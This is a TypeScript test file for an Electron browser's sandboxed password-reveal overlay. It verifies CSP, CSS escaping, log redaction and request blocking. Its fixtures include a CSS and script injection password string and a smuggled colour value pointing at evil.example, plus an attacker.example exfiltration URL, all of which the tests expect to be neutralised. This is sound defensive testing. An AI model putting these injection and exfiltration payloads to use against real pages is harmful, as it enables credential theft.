import { describe, expect, it, vi } from "vitest";

import type { ChromeSurfaceRef } from "../bridge/chrome.js";
import type { PasswordPrompt } from "../src/browser-password-page.js";
import {
  PASSWORD_REVEAL_CSP,
  PASSWORD_REVEAL_DOCUMENT_HTML,
  PASSWORD_REVEAL_DOCUMENT_URL,
  PASSWORD_REVEAL_PARTITION,
  PASSWORD_REVEAL_WEB_PREFERENCES,
  buildPasswordRevealCss,
  computePasswordRevealDipBounds,
  createLockedPasswordRevealViewFactory,
  createPasswordRevealController,
  escapePasswordRevealCssString,
  redactUrlForLog,
  type ElectronLikeWebContentsView,
  type PasswordRevealDipBounds,
  type PasswordRevealOverlayMount,
  type PasswordRevealViewHandle,
} from "../src/browser-chrome-bridge/index.js";

function createFakeView(options: { readonly asyncLoad?: boolean } = {}): PasswordRevealViewHandle & {
  readonly loadedUrls: string[];
  readonly insertedCss: Array<{ readonly key: string; readonly css: string; readonly origin?: "author" | "user" }>;
  readonly removedCssKeys: string[];
  readonly boundsHistory: PasswordRevealDipBounds[];
  readonly zoomHistory: number[];
  closed: boolean;
  resolvePendingLoad?: () => void;
} {
  let destroyed = false;
  let cssSeq = 0;
  const loadedUrls: string[] = [];
  const insertedCss: Array<{ readonly key: string; readonly css: string; readonly origin?: "author" | "user" }> = [];
  const removedCssKeys: string[] = [];
  const boundsHistory: PasswordRevealDipBounds[] = [];
  const zoomHistory: number[] = [];
  const handle: PasswordRevealViewHandle & {
    readonly loadedUrls: string[];
    readonly insertedCss: Array<{ readonly key: string; readonly css: string; readonly origin?: "author" | "user" }>;
    readonly removedCssKeys: string[];
    readonly boundsHistory: PasswordRevealDipBounds[];
    readonly zoomHistory: number[];
    closed: boolean;
    resolvePendingLoad?: () => void;
  } = {
    loadedUrls,
    insertedCss,
    removedCssKeys,
    boundsHistory,
    zoomHistory,
    closed: false,
    loadUrl(url: string) {
      loadedUrls.push(url);
      if (options.asyncLoad && url !== "about:blank") {
        return new Promise<void>((resolve) => {
          handle.resolvePendingLoad = resolve;
        });
      }
      return undefined;
    },
    insertCss(css: string, cssOptions?: { readonly cssOrigin?: "author" | "user" }) {
      const key = `css-${++cssSeq}`;
      insertedCss.push({ key, css, origin: cssOptions?.cssOrigin });
      return key;
    },
    removeInsertedCss(key: string) {
      removedCssKeys.push(key);
    },
    setBounds(bounds: PasswordRevealDipBounds) {
      boundsHistory.push(bounds);
    },
    setZoomFactor(z: number) {
      zoomHistory.push(z);
    },
    close() {
      destroyed = true;
      handle.closed = true;
    },
    isDestroyed() {
      return destroyed;
    },
  };
  return handle;
}

describe("isolated password reveal overlay controller (zero plaintext in URL)", () => {
  it("uses a constant secret-free static skeleton document with style-src 'none' and defends against CSS breakout", () => {
    expect(PASSWORD_REVEAL_CSP).toContain("default-src 'none'");
    expect(PASSWORD_REVEAL_CSP).toContain("style-src 'none'");
    expect(PASSWORD_REVEAL_CSP).toContain("script-src 'none'");
    expect(PASSWORD_REVEAL_DOCUMENT_HTML).toContain(`content="${PASSWORD_REVEAL_CSP}"`);
    expect(PASSWORD_REVEAL_DOCUMENT_HTML).not.toMatch(/<(?:style|script|img|iframe|object|embed|svg|link|form|input|button|a)\b/iu);
    expect(PASSWORD_REVEAL_DOCUMENT_URL.startsWith("data:text/html;charset=utf-8,")).toBe(true);

    const hostilePassword = `";}html,body{background:url(https://evil.example/leak)}/*<script>alert('x')</script>\\비밀`;
    const escaped = escapePasswordRevealCssString(hostilePassword);
    expect(escaped).not.toContain('"');
    expect(escaped).not.toContain("'");
    expect(escaped).not.toContain("{");
    expect(escaped).not.toContain("}");
    expect(escaped).not.toContain(";");
    expect(escaped).not.toContain("(");
    expect(escaped).not.toContain(")");
    expect(escaped).not.toContain("<");

    const css = buildPasswordRevealCss(hostilePassword, {
      scheme: "dark",
      foreground: "red; background: url(https://evil.example/leak)",
      background: "#112233",
    });
    expect(css).not.toContain("https://evil.example");
    expect(css).toContain("background:#112233");
    expect(css).toContain("color:#f5f5f7");
    expect(css).toContain(`.pw::after{content:"${escaped}";}`);
  });

  it("redacts data: URLs to byte length only and locks down webPreferences, exact URL allowlist, and fail-load logging", () => {
    const secretDataUrl = "data:text/html;charset=utf-8,S3cr3t-Plaintext-Password!";
    expect(redactUrlForLog(secretDataUrl)).toBe(`data:${Buffer.byteLength(secretDataUrl, "utf8")}B`);
    expect(redactUrlForLog(secretDataUrl)).not.toContain("S3cr3t");
    expect(redactUrlForLog("https://user:pass@example.com/secret?token=abc#frag")).toBe("https://example.com");
    expect(redactUrlForLog("about:blank")).toBe("about:");

    expect(PASSWORD_REVEAL_WEB_PREFERENCES).toEqual({
      sandbox: true,
      contextIsolation: true,
      nodeIntegration: false,
      nodeIntegrationInWorker: false,
      nodeIntegrationInSubFrames: false,
      javascript: false,
      webSecurity: true,
      webviewTag: false,
      allowRunningInsecureContent: false,
      spellcheck: false,
      navigateOnDragDrop: false,
      backgroundThrottling: false,
      partition: PASSWORD_REVEAL_PARTITION,
    });
    expect(PASSWORD_REVEAL_PARTITION.startsWith("persist:")).toBe(false);
    expect("preload" in (PASSWORD_REVEAL_WEB_PREFERENCES as unknown as Record<string, unknown>)).toBe(false);

    const captured: {
      windowOpenHandler: (() => { action: "deny" }) | null;
      permReqHandler: ((wc: unknown, perm: string, cb: (allow: boolean) => void) => void) | null;
      permCheckHandler: (() => boolean) | null;
      beforeReqHandler: ((details: { url: string }, cb: (res: { cancel?: boolean }) => void) => void) | null;
      willNavigate: ((e: { preventDefault(): void }) => void) | null;
      didFailLoad: ((e: unknown, code: number, desc: string, url: string) => void) | null;
    } = {
      windowOpenHandler: null,
      permReqHandler: null,
      permCheckHandler: null,
      beforeReqHandler: null,
      willNavigate: null,
      didFailLoad: null,
    };

    const fakeElectronView: ElectronLikeWebContentsView = {
      webContents: {
        setWindowOpenHandler(h) { captured.windowOpenHandler = h; },
        on(event: string, listener: (...args: never[]) => void) {
          if (event === "will-navigate") captured.willNavigate = listener as unknown as (e: { preventDefault(): void }) => void;
          if (event === "did-fail-load") captured.didFailLoad = listener as unknown as (e: unknown, code: number, desc: string, url: string) => void;
        },
        loadURL: vi.fn(async () => undefined),
        insertCSS: vi.fn(async () => "css-key-1"),
        removeInsertedCSS: vi.fn(async () => undefined),
        setZoomFactor: vi.fn(),
        close: vi.fn(),
        isDestroyed: () => false,
        session: {
          setPermissionRequestHandler(h) { captured.permReqHandler = h; },
          setPermissionCheckHandler(h) { captured.permCheckHandler = h; },
          webRequest: {
            onBeforeRequest(_filter, listener) { captured.beforeReqHandler = listener; },
          },
        },
      },
      setBounds: vi.fn(),
      setBackgroundColor: vi.fn(),
    };

    const blockedLog: string[] = [];
    const loadFailLog: Array<{ readonly errorCode: number; readonly description: string; readonly url: string }> = [];
    const factory = createLockedPasswordRevealViewFactory(() => fakeElectronView, {
      onBlockedRequest: (u) => blockedLog.push(u),
      onLoadFailed: (info) => loadFailLog.push(info),
    });
    factory(PASSWORD_REVEAL_WEB_PREFERENCES);

    expect(captured.windowOpenHandler?.()).toEqual({ action: "deny" });
    const navEvent = { preventDefault: vi.fn() };
    captured.willNavigate?.(navEvent);
    expect(navEvent.preventDefault).toHaveBeenCalledTimes(1);

    const permCb = vi.fn();
    captured.permReqHandler?.({}, "clipboard-read", permCb);
    expect(permCb).toHaveBeenCalledWith(false);
    expect(captured.permCheckHandler?.()).toBe(false);

    // Exact static skeleton URL and about:blank are allowed; arbitrary data: URLs & HTTP are blocked!
    const allowSkeleton = vi.fn();
    captured.beforeReqHandler?.({ url: PASSWORD_REVEAL_DOCUMENT_URL }, allowSkeleton);
    expect(allowSkeleton).toHaveBeenCalledWith({ cancel: false });

    const blockOtherData = vi.fn();
    captured.beforeReqHandler?.({ url: secretDataUrl }, blockOtherData);
    expect(blockOtherData).toHaveBeenCalledWith({ cancel: true });

    const blockHttp = vi.fn();
    captured.beforeReqHandler?.({ url: "https://attacker.example/exfil?pw=1" }, blockHttp);
    expect(blockHttp).toHaveBeenCalledWith({ cancel: true });

    // Blocked request callback receives ONLY length for data: URLs and origin for http URLs.
    expect(blockedLog).toEqual([`data:${Buffer.byteLength(secretDataUrl, "utf8")}B`, "https://attacker.example"]);
    expect(JSON.stringify(blockedLog)).not.toContain("S3cr3t");
    expect(JSON.stringify(blockedLog)).not.toContain("pw=1");

    // did-fail-load callback also logs only byte length for data: URLs.
    captured.didFailLoad?.({}, -3, "ERR_ABORTED", secretDataUrl);
    expect(loadFailLog).toEqual([
      { errorCode: -3, description: "ERR_ABORTED", url: `data:${Buffer.byteLength(secretDataUrl, "utf8")}B` },
    ]);
    expect(JSON.stringify(loadFailLog)).not.toContain("S3cr3t");
  });

  it("never places plaintext in loaded URLs, swaps CSS on content change without reloading, and wipes cleanly on hide", async () => {
    const views: ReturnType<typeof createFakeView>[] = [];
    const mountCalls: Array<{ readonly op: string; readonly windowId: string; readonly bounds?: PasswordRevealDipBounds }> = [];
    const mount: PasswordRevealOverlayMount = {
      attach(windowId, _view, bounds) { mountCalls.push({ op: "attach", windowId, bounds }); },
      updateBounds(windowId, _view, bounds) { mountCalls.push({ op: "updateBounds", windowId, bounds }); },
      detach(windowId) { mountCalls.push({ op: "detach", windowId }); },
    };

    const controller = createPasswordRevealController({
      createView: () => {
        const v = createFakeView();
        views.push(v);
        return v;
      },
      mount,
    });

    const surface: ChromeSurfaceRef = { connectionId: "home", surfaceId: "s-1" };
    const savePrompt: PasswordPrompt = {
      kind: "save-prompt",
      viewId: "tab-1",
      origin: "https://login.example.org",
      username: "alice",
      password: "MySecretPassword!1",
      mode: "save",
    };

    // 1. Show at CSS rect with 1.5x zoom -> loads ONLY constant skeleton URL (zero plaintext in URL) + inserts author CSS.
    expect(
      controller.update({
        surface,
        windowId: "win-main",
        promptId: "password-tab-1",
        rect: { x: 100, y: 200, width: 160, height: 20 },
        prompt: savePrompt,
        zoom: 1.5,
      }),
    ).toBe(true);
    expect(controller.hasActive(surface)).toBe(true);
    expect(views).toHaveLength(1);
    expect(views[0]!.loadedUrls).toEqual([PASSWORD_REVEAL_DOCUMENT_URL]);
    expect(decodeURIComponent(views[0]!.loadedUrls[0]!)).not.toContain("MySecretPassword!1");
    expect(views[0]!.insertedCss).toHaveLength(1);
    expect(views[0]!.insertedCss[0]!.origin).toBe("author");
    expect(views[0]!.insertedCss[0]!.css).toContain('content:"MySecretPassword!1"');
    expect(mountCalls).toEqual([
      { op: "attach", windowId: "win-main", bounds: { x: 150, y: 300, width: 240, height: 30 } },
    ]);

    // 2. Repositioning updates bounds without reloading URL or reinserting CSS (zero flicker).
    expect(
      controller.update({
        surface,
        windowId: "win-main",
        promptId: "password-tab-1",
        rect: { x: 120, y: 210, width: 160, height: 20 },
        prompt: savePrompt,
        zoom: 1.5,
      }),
    ).toBe(true);
    expect(views[0]!.loadedUrls).toHaveLength(1);
    expect(views[0]!.insertedCss).toHaveLength(1);
    expect(mountCalls[1]).toEqual({
      op: "updateBounds",
      windowId: "win-main",
      bounds: { x: 180, y: 315, width: 240, height: 30 },
    });

    // 3. Password change swaps CSS in place (removes old CSS key, inserts new CSS, zero URL reload).
    const updatedPrompt: PasswordPrompt = { ...savePrompt, password: "UpdatedSecret!2" };
    expect(
      controller.update({
        surface,
        windowId: "win-main",
        promptId: "password-tab-1",
        rect: { x: 120, y: 210, width: 160, height: 20 },
        prompt: updatedPrompt,
        zoom: 1.5,
      }),
    ).toBe(true);
    expect(views[0]!.loadedUrls).toHaveLength(1);
    expect(views[0]!.removedCssKeys).toEqual(["css-1"]);
    expect(views[0]!.insertedCss).toHaveLength(2);
    expect(views[0]!.insertedCss[1]!.css).toContain('content:"UpdatedSecret!2"');

    // 4. Mismatched promptId refuses and tears down (removes active CSS key, wipes to about:blank, closes).
    expect(
      controller.update({
        surface,
        windowId: "win-main",
        promptId: "password-tab-other",
        rect: { x: 100, y: 200, width: 160, height: 20 },
        prompt: updatedPrompt,
        zoom: 1.5,
      }),
    ).toBe(false);
    expect(controller.hasActive(surface)).toBe(false);
    expect(views[0]!.removedCssKeys).toEqual(["css-1", "css-2"]);
    expect(views[0]!.loadedUrls.at(-1)).toBe("about:blank");
    expect(views[0]!.closed).toBe(true);
    expect(mountCalls.at(-1)).toEqual({ op: "detach", windowId: "win-main" });

    // 5. Async loadURL waits before injecting CSS, and teardown before load resolves skips injection cleanly.
    const asyncViews: ReturnType<typeof createFakeView>[] = [];
    const asyncController = createPasswordRevealController({
      createView: () => {
        const v = createFakeView({ asyncLoad: true });
        asyncViews.push(v);
        return v;
      },
      mount,
    });
    expect(
      asyncController.update({
        surface,
        windowId: "win-main",
        promptId: "password-tab-1",
        rect: { x: 10, y: 20, width: 120, height: 20 },
        prompt: savePrompt,
        zoom: 1,
      }),
    ).toBe(true);
    expect(asyncViews[0]!.insertedCss).toHaveLength(0);
    asyncViews[0]!.resolvePendingLoad?.();
    await Promise.resolve();
    await Promise.resolve();
    expect(asyncViews[0]!.insertedCss).toHaveLength(1);
    asyncController.syncPrompt(surface, null);
    expect(asyncController.hasActive(surface)).toBe(false);
    expect(asyncViews[0]!.removedCssKeys).toEqual(["css-1"]);
    expect(asyncViews[0]!.closed).toBe(true);

    // Teardown while loadURL is still pending prevents late insertCss completely.
    asyncController.update({
      surface,
      windowId: "win-main",
      promptId: "password-tab-1",
      rect: { x: 10, y: 20, width: 120, height: 20 },
      prompt: savePrompt,
      zoom: 1,
    });
    asyncController.clearForSurface(surface);
    asyncViews[1]!.resolvePendingLoad?.();
    await Promise.resolve();
    await Promise.resolve();
    expect(asyncViews[1]!.insertedCss).toHaveLength(0);

    // Clamping keeps DIP bounds strictly inside viewport bounds.
    expect(
      computePasswordRevealDipBounds(
        { x: 950, y: 780, width: 200, height: 40 },
        1,
        { x: 0, y: 0, width: 1000, height: 800 },
      ),
    ).toEqual({ x: 950, y: 780, width: 50, height: 20 });
  });
});
